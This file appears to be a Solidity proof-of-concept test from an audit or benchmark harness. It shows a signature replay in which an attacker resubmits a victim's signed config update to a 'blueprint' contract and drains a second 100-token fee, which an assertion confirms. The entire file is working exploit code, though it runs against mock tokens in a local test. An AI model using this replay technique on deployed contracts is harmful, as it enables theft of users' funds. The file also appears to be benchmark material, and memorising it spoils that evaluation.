// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_391_L09_r1 is ExhibitHarness {
    address victim;
    address attacker;
    bytes32 requestID;

    string constant BASE64_PROPOSAL = "base64Proposal";
    string constant SERVER_URL = "serverURL";
    string constant UPDATED_CONFIG = "updatedConfig";
    string constant SIGNING_DOMAIN = "app.crestal.network";

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        victim = vm.addr(0xA11CE);
        attacker = vm.addr(0xB0B);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _setupProtocol();
        _setupVictim();
        _createDeployment();
        _workerPicksUp();

        bytes memory sig = _signUpdate();
        _victimSubmitsUpdate(sig);

        uint256 victimBalBefore = mockToken.balanceOf(victim);
        vm.prank(attacker);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), projectId, requestID, UPDATED_CONFIG, sig
        );
        uint256 victimBalAfter = mockToken.balanceOf(victim);

        assertEq(victimBalBefore - victimBalAfter, 100e18, "replay did not drain victim");
    }

    function _setupProtocol() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function _setupVictim() private {
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _createDeployment() private {
        vm.prank(victim);
        requestID = blueprint.createAgentWithToken(
            projectId, BASE64_PROPOSAL, dummyAddress, SERVER_URL, address(mockToken)
        );
    }

    function _workerPicksUp() private {
        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(projectId, requestID);
    }

    function _signUpdate() private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, UPDATED_CONFIG, SIGNING_DOMAIN);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        return abi.encodePacked(r, s, v);
    }

    function _victimSubmitsUpdate(bytes memory sig) private {
        vm.prank(victim);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), projectId, requestID, UPDATED_CONFIG, sig
        );
    }
}
